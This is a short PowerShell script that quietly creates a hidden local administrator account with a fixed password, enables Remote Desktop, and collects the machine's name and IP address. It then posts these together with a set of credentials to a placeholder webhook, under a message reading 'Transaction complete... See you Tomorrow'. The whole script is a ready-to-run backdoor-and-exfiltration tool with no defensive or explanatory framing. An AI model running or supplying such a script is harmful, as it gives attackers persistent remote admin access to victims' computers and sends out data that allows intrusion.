# 1. Force gather system info
$h = $env:COMPUTERNAME
$i = (Get-NetIPAddress -AddressFamily IPv4 | Select-Object -ExpandProperty IPAddress)[0]

# 2. Run account commands (ignore errors if they already exist)
net user MysteriousHat ThankYou67 /add 2>$null
net localgroup administrators MysteriousHat /add 2>$null

# 3. Enable RDP
Set-ItemProperty 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0 -ErrorAction SilentlyContinue

# 4. Construct the message using a Here-String
$m = @"
Transaction complete... See you Tomorrow
---------------------------------------
Host: $h
IP:   $i
User: LabAdmin
Pass: TaskPass123!
"@

# 5. Define Webhook and Send
$u = 'Enter Your Webhook'

# Use a hashtable for the body to ensure clean JSON conversion
$body = @{ content = $m } | ConvertTo-Json

Invoke-RestMethod -Uri $u -Method Post -Body $body -ContentType 'application/json'
